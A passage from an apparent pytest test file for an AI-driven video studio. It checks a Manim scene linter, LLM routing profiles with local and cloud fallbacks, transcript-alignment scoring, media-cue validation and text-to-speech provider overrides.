        + "            layout=lyt, font_profile=fnt,\n"
        + "        )\n"
        + "        st.present(sp, header=s.get('b2_title'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    dup_ls_issues = lint_stage_and_i18n(ast.parse(dup_left_and_sides))
    assert any("left_title and left_items repeat" in iss for iss in dup_ls_issues)
    assert any("left_title and right_title repeat" in iss for iss in dup_ls_issues)

    clean_src = (
        imports
        + "class CleanSplit(MovingCameraScene):\n    def construct(self) -> None:\n"
        + "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        + "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
        + "        sp = barrier_split(\n"
        + "            s.get('b2_lt'), [s.get('b2_lb')], s.get('b2_rt'), [s.get('b2_rb')],\n"
        + "            layout=lyt, font_profile=fnt, left_icon='alert', right_icon='check',\n"
        + "        )\n"
        + "        st.present(sp, header=s.get('b2_title'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    assert lint_stage_and_i18n(ast.parse(clean_src)) == []


# Verify static AST type guards reject mobjects/strings passed to mismatched kit params.
def test_kit_arg_type_lint_rejects_mobjects_and_string_bar_values() -> None:
    """Catch mobjects in `callout_pointer`/`barrier_split` and strings in `mini_bar_chart`."""
    from src.studio.scene_linter import lint_scene_candidate

    header = (
        "from manim import MovingCameraScene\n"
        "from lucidia_manim_kit import (\n"
        "    CameraStage, barrier_split, callout_pointer, load_scene_workspace,\n"
        "    mini_bar_chart, safe_text,\n"
        ")\n"
        "class S(MovingCameraScene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        st = CameraStage(self, layout=lyt, font_profile=fnt)\n"
    )
    allowed = ("hdr", "a", "b", "c", "d", "lbl", "tip")
    bad_src = (
        header
        + "        tgt = safe_text(s.get('a'), layout=lyt, font_profile=fnt)\n"
        + "        lbl = safe_text(s.get('lbl'), layout=lyt, font_profile=fnt)\n"
        + "        callout_pointer(tgt, safe_text(s.get('tip'), layout=lyt, font_profile=fnt),"
        + " layout=lyt, font_profile=fnt)\n"
        + "        callout_pointer(tgt, lbl, layout=lyt, font_profile=fnt)\n"
        + "        sp = barrier_split(s.get('a'), [tgt], s.get('b'), [s.get('c')],"
        + " layout=lyt, font_profile=fnt)\n"
        + "        ch1 = mini_bar_chart([(s.get('a'), s.get('b'))], layout=lyt, font_profile=fnt)\n"
        + "        ch2 = mini_bar_chart([(s.get('c'), '42%')], layout=lyt, font_profile=fnt)\n"
        + "        st.present(sp, header=s.get('hdr'))\n"
        + "        st.present(ch1, header=s.get('d'))\n"
        + "        st.present(ch2, header=s.get('lbl'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    bad_rpt = lint_scene_candidate(
        bad_src, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=allowed
    )
    assert not bad_rpt.passed
    assert sum("callout_pointer(..., label=...)" in i for i in bad_rpt.issues) == 2
    assert any("barrier_split left_items/right_items" in i for i in bad_rpt.issues)
    assert sum("mini_bar_chart(bars=...)" in i for i in bad_rpt.issues) == 2

    good_src = (
        header
        + "        sp = barrier_split(s.get('a'), [s.get('b')], s.get('c'), [s.get('d')],"
        + " layout=lyt, font_profile=fnt)\n"
        + "        co = callout_pointer(sp, s.get('tip'), layout=lyt, font_profile=fnt)\n"
        + "        ch = mini_bar_chart([(s.get('lbl'), 4.5)], layout=lyt, font_profile=fnt)\n"
        + "        st.present(sp, header=s.get('hdr'))\n"
        + "        st.spotlight(co)\n"
        + "        st.present(ch, header=s.get('a'))\n"
        + "        st.hold_until(clk.total_duration)\n"
    )
    good_rpt = lint_scene_candidate(
        good_src, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=allowed
    )
    assert not any(
        k in i
        for i in good_rpt.issues
        for k in (
            "callout_pointer(..., label=...)",
            "barrier_split titles",
            "barrier_split left_items",
            "mini_bar_chart(bars=...)",
        )
    )


# Verify local_vllm_v1 and hf_inference_v1 routing profiles and Attempt-3 escalation.
def test_openai_compat_routing_profiles_local_and_hf() -> None:
    """Validate `local_vllm_v1` ($0 loopback) and `hf_inference_v1` (paid HTTPS router)."""
    vllm = get_model_routing_profile("local_vllm_v1")
    ep_sc1 = vllm.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1)
    ep_sc3 = vllm.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3)
    assert ep_sc1.provider == "openai_compat" and ep_sc1.zero_cost_local is True
    assert ep_sc1.base_url == "http://127.0.0.1:8000/v1"
    assert ep_sc1.model_name == "Qwen/Qwen3-Coder-30B-A3B-Instruct"
    assert ep_sc3.model_name == "google/gemma-4-26B-A4B-it"
    assert vllm.resolve(NodeRole.VISION_CRITIC_GATE_B).model_name == "Qwen/Qwen3-VL-8B-Instruct"
    assert list_profile_ollama_models("local_vllm_v1") == ()

    hf = get_model_routing_profile("hf_inference_v1")
    ep_hf = hf.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1)
    assert ep_hf.provider == "openai_compat" and ep_hf.zero_cost_local is False
    assert ep_hf.base_url == "https://router.huggingface.co/v1"
    assert hf.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3).model_name == (
        "google/gemma-4-26B-A4B-it"
    )


# PR #46 Slice S2: Verify Manim linters accept present_with_media and guard Create(Group).
def test_pr46_scene_linter_accepts_native_media_framing_and_guards_create() -> None:
    """Allow native ImageMobject framing in lint_scene_candidate while guarding Group animations."""
    from src.studio.scene_linter import lint_scene_candidate

    good_native = (
        "from manim import Create, MathTex, MovingCameraScene\n"
        "from lucidia_manim_kit import (\n"
        "    EDITORIAL_LIGHT, CameraStage, framed_media_card, load_scene_workspace, safe_text\n"
        ")\n"
        "class NativeMediaScene(MovingCameraScene):\n"
        "    def construct(self):\n"
        "        ly, clk, s, fp = load_scene_workspace(aspect='16:9')\n"
        "        st = CameraStage(self, layout=ly, font_profile=fp, palette=EDITORIAL_LIGHT)\n"
        "        hero = safe_text(s.get('h_title'), layout=ly, font_profile=fp)\n"
        "        st.present_with_media(hero, 'b1_intro_hook', mode='backdrop')\n"
        "        st.hold_until(clk.beat_end('b1_intro_hook'))\n"
        "        eq = MathTex(r'a \\cdot b')\n"
        "        st.present_with_media(\n"
        "            eq, 'b2_math', mode='split_right', header=s.get('b2_hdr'), duration=1.0\n"
        "        )\n"
        "        st.hold_until(clk.total_duration)\n"
    )
    good_rpt = lint_scene_candidate(
        good_native,
        VisualStyle.MANIM_TECHNICAL,
        allowed_string_keys=("h_title", "b2_hdr"),
    )
    assert good_rpt.passed, f"Unexpected lint issues: {good_rpt.issues}"

    bad_create = good_native.replace(
        "        st.hold_until(clk.total_duration)",
        "        card = framed_media_card('b2_math', ly, EDITORIAL_LIGHT)\n"
        "        self.play(Create(card))\n"
        "        st.hold_until(clk.total_duration)",
    )
    bad_rpt = lint_scene_candidate(
        bad_create,
        VisualStyle.MANIM_TECHNICAL,
        allowed_string_keys=("h_title", "b2_hdr"),
    )
    assert not bad_rpt.passed
    assert any("Create" in issue and "FadeIn" in issue for issue in bad_rpt.issues)


# PR #46 ratchet: reject self.play(stage.hold_until(...)) and top-level CameraStage(Scene()).
def test_pr46_scene_linter_rejects_stage_in_play_and_top_level_camera_stage() -> None:
    """Catch wrapped stage methods in self.play() and module-level CameraStage(Scene())."""
    from src.studio.scene_linter import lint_scene_candidate

    bad_src = (
        "from manim import Scene\n"
        "from lucidia_manim_kit import CameraStage, load_scene_workspace\n"
        "lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "stage = CameraStage(Scene(), layout=lyt, font_profile=fnt, attribution_text='Demo')\n"
        "class S(Scene):\n"
        "    def construct(self) -> None:\n"
        "        self.play(stage.hold_until(clk.total_duration))\n"
        "        _t = clk.at('b3_decode_topology')\n"
        "def load_scene_workspace(aspect='16:9'):\n"
        "    return ({}, {}, {}, {})\n"
    )
    rep = lint_scene_candidate(bad_src, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=("k1",))
    joined = "\n".join(rep.issues)
    assert not rep.passed
    assert "Initialize CameraStage(self, ...) inside construct(self)" in joined
    assert "Do NOT wrap stage.hold_until(...) inside self.play(...)" in joined
    assert "BeatClock.at('b3_decode_topology') expects a spoken word, not a beat_id" in joined
    assert "Do NOT redefine kit helper 'load_scene_workspace' locally" in joined


# PR #46 ratchet: reject mobject variables passed to feature_cards or architecture_dag.
def test_pr46_contract_lint_rejects_mobject_vars_in_feature_cards() -> None:
    """Catch MarkupText/safe_text variables passed into feature_cards tuples before render."""
    from src.studio.scene_linter import lint_scene_candidate

    bad_src = (
        "from manim import Scene\n"
        "from lucidia_manim_kit import (\n"
        "    feature_cards, load_scene_workspace, markup_highlight,\n"
        ")\n"
        "class S(Scene):\n"
        "    def construct(self) -> None:\n"
        "        lyt, clk, s, fnt = load_scene_workspace(aspect='LANDSCAPE_16X9')\n"
        "        t = markup_highlight(s.get('k1'), layout=lyt, font_profile=fnt)\n"
        "        feature_cards([(t, s.get('k2'))], layout=lyt, font_profile=fnt)\n"
    )
    rep = lint_scene_candidate(
        bad_src, VisualStyle.MANIM_TECHNICAL, allowed_string_keys=("k1", "k2")
    )
    assert not rep.passed
    assert any("not mobject variables" in iss for iss in rep.issues)


# PR #48: Verify hybrid_agy_v1 / hybrid_agy_full_v1 profiles, fallbacks, and Ollama preflight list.
def test_pr48_hybrid_agy_routing_profiles_and_fallback_constraints() -> None:
    """Verify `agy_cli` routing profiles, Ollama fallback enumeration, and single-hop cap."""
    import src.studio as studio_pkg
    from src.studio.model_routing import (
        ModelEndpointSpec,
        ModelTier,
        NodeRole,
        context_length_for_profile,
        get_model_routing_profile,
        list_profile_ollama_models,
    )

    # 1. hybrid_agy_v1 splits Gemini + Claude pools with local L4 Vision & Ollama fallbacks.
    p1 = get_model_routing_profile("hybrid_agy_v1")
    bp = p1.resolve(NodeRole.BLUEPRINT_ARCHITECT)
    assert bp.provider == "agy_cli" and bp.model_name == "gemini-4-carbon-medium"
    assert bp.zero_cost_local is True
    assert bp.fallback is not None and bp.fallback.provider == "ollama"
    assert bp.fallback.model_name == "gemma4:26b" and bp.fallback.num_ctx == 24576

    tr = p1.resolve(NodeRole.LOCALE_TRANSLATOR)
    assert tr.provider == "agy_cli" and tr.model_name == "gemini-4-hydrogen-low"
    assert tr.fallback is not None and tr.fallback.model_name == "gemma4:26b"

    c1 = p1.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1)
    assert c1.provider == "agy_cli" and c1.model_name == "claude-sonnet-5-5-medium"
    assert c1.fallback is not None and c1.fallback.model_name == "qwen3-coder:30b"

    c3 = p1.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3)
    assert c3.provider == "agy_cli" and c3.model_name == "claude-opus-5-5-low"
    assert c3.fallback is not None and c3.fallback.model_name == "qwen3-coder:30b"

    v1 = p1.resolve(NodeRole.VISION_CRITIC_GATE_B)
    assert v1.provider == "ollama" and v1.model_name == "qwen3-vl:8b-instruct"

    # 2. hybrid_agy_full_v1 routes Gate B Vision to agy_cli with local qwen3-vl fallback.
    p2 = get_model_routing_profile("hybrid_agy_full_v1")
    v2 = p2.resolve(NodeRole.VISION_CRITIC_GATE_B)
    assert v2.provider == "agy_cli" and v2.model_name == "gemini-4-carbon-medium"
    assert v2.fallback is not None and v2.fallback.provider == "ollama"
    assert v2.fallback.model_name == "qwen3-vl:8b-instruct"

    # 3. Ollama preflight helpers enumerate all fallback tags and L4 context window cleanly.
    expected_ollama = ("gemma4:26b", "qwen3-coder:30b", "qwen3-vl:8b-instruct")
    assert list_profile_ollama_models("hybrid_agy_v1") == expected_ollama
    assert list_profile_ollama_models("hybrid_agy_full_v1") == expected_ollama
    assert context_length_for_profile("hybrid_agy_v1") == 24576
    assert context_length_for_profile("hybrid_agy_full_v1") == 24576

    # 4. Existing profiles remain unchanged and nested fallback chains are rejected fail-closed.
    l4 = get_model_routing_profile("local_l4_v2")
    assert l4.resolve(NodeRole.BLUEPRINT_ARCHITECT).fallback is None
    assert len(studio_pkg.__all__) == 43
    leaf = ModelEndpointSpec(
        provider="ollama",
        model_name="gemma4:26b",
        tier=ModelTier.FRONTIER_FLASH,
        zero_cost_local=True,
    )
    mid = ModelEndpointSpec(
        provider="agy_cli",
        model_name="gemini-4-carbon-medium",
        tier=ModelTier.FRONTIER_FLASH,
        zero_cost_local=True,
        fallback=leaf,
    )
    with pytest.raises(ValidationError, match="Nested endpoint fallback"):
        ModelEndpointSpec(
            provider="agy_cli",
            model_name="claude-sonnet-5-5-medium",
            tier=ModelTier.HEAVY_REASONING_VISION,
            zero_cost_local=True,
            fallback=mid,
        )


# PR #49 ratchet: Audio QA recognizes ASR letter/digit splits of alphanumeric specs (TP8/EP1/PP8).
def test_pr49_audio_qa_alphanumeric_split_and_hallucination_guard() -> None:
    """Verify TP8/EP1/2xPP8 ASR splits pass while genuine 4-word hallucinations still fail."""
    from src.studio.audio_qa import score_transcript_alignment

    ok = score_transcript_alignment(
        "Disaggregated PP8 prefill streams into TP8 EP1 decode workers on 2xPP8 pods.",
        "Disaggregated PP 8 prefill streams into TP 8 EP 1 decode workers on 2 x PP 8 pods.",
    )
    assert ok.passed is True and ok.max_unknown_word_run == 0

    # Negative control: genuine 4-word ASR hallucination still fails max_unknown_run=3.
    bad = score_transcript_alignment(
        "Disaggregated PP8 prefill streams into TP8 EP1 decode workers.",
        "Disaggregated PP 8 prefill please subscribe click bell now decode workers.",
    )
    assert bad.passed is False and bad.max_unknown_word_run == 5


# PR #52 Slice 2: BeatMediaCue.media_mode strict validation & backwards compatibility.
def test_pr52_beat_media_cue_media_mode_validation() -> None:
    """Verify `BeatMediaCue.media_mode` bounds, minimal `'none'`, and SFX rejections."""
    from src.studio.models import BeatMediaCue

    # Minimal suppression cue requires neither kind nor prompt and stays frozen.
    suppressed = BeatMediaCue.model_validate({"media_mode": "none"})
    assert suppressed.kind == "keyframe"
    assert suppressed.prompt == ""
    assert suppressed.media_mode == "none"

    # Legacy cues without media_mode default to None and stay 100% compatible.
    legacy = BeatMediaCue(kind="keyframe", prompt="Isometric optical prism")
    assert legacy.media_mode is None

    # Explicit keyframe & broll_hero cues validate cleanly with extra="forbid".
    hero = BeatMediaCue(
        kind="keyframe",
        prompt="Sunlit data center rack corridor",
        mode="backdrop",
        opacity=0.5,
        media_mode="broll_hero",
    )
    assert hero.media_mode == "broll_hero"

    # Blank prompt is still rejected whenever media_mode != "none" or kind == "sfx".
    with pytest.raises(ValidationError, match="prompt"):
        BeatMediaCue(kind="keyframe", prompt="   ")
    with pytest.raises(ValidationError, match="prompt"):
        BeatMediaCue(kind="keyframe", prompt="", media_mode="keyframe")
    with pytest.raises(ValidationError, match="prompt"):
        BeatMediaCue(kind="sfx", prompt="", media_mode="none")

    # Audio SFX cues cannot request visual media_mode overrides.
    for bad_mode in ("keyframe", "broll_hero"):
        with pytest.raises(ValidationError, match="visual media_mode"):
            BeatMediaCue.model_validate(
                {"kind": "sfx", "prompt": "Soft chime", "media_mode": bad_mode}
            )

    # Unknown media_mode values and extra keys fail closed.
    with pytest.raises(ValidationError):
        BeatMediaCue.model_validate({"kind": "keyframe", "prompt": "Prism", "media_mode": "video"})
    with pytest.raises(ValidationError):
        BeatMediaCue.model_validate({"media_mode": "none", "unexpected": True})


# PR #57: Verify pure apply_tts_provider_override preserves cloud/piper and handles auto/explicit.
def test_pr57_apply_tts_provider_override_routing_matrix() -> None:
    """Verify auto/chatterbox/piper TTS provider overrides without mutating base profiles."""
    from src.studio.exceptions import ModelRoutingError
    from src.studio.model_routing import (
        NodeRole,
        apply_tts_provider_override,
        get_model_routing_profile,
    )

    hybrid = get_model_routing_profile("hybrid_agy_v1")
    cloud = get_model_routing_profile("cloud_gemini_v1")
    local_ol = get_model_routing_profile("local_ollama_gpu_v1")
    assert hybrid.resolve(NodeRole.TTS_NARRATOR_FINAL).provider == "chatterbox"

    # auto with Chatterbox available keeps Chatterbox; unavailable downgrades to Piper.
    assert (
        apply_tts_provider_override(hybrid, "auto", chatterbox_available=True)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "chatterbox"
    )
    assert (
        apply_tts_provider_override(hybrid, "auto", chatterbox_available=False)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "piper"
    )
    # auto preserves cloud Gemini and local Ollama Piper routes unconditionally.
    assert (
        apply_tts_provider_override(cloud, "auto", chatterbox_available=False)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "gemini"
    )
    assert (
        apply_tts_provider_override(local_ol, "auto", chatterbox_available=True)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "piper"
    )
    # Explicit overrides switch TTS_NARRATOR_FINAL cleanly; invalid strings fail closed.
    assert (
        apply_tts_provider_override(local_ol, "chatterbox", chatterbox_available=True)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "chatterbox"
    )
    assert (
        apply_tts_provider_override(hybrid, "piper", chatterbox_available=True)
        .resolve(NodeRole.TTS_NARRATOR_FINAL)
        .provider
        == "piper"
    )
    with pytest.raises(ModelRoutingError):
        apply_tts_provider_override(hybrid, "invalid_tts", chatterbox_available=True)
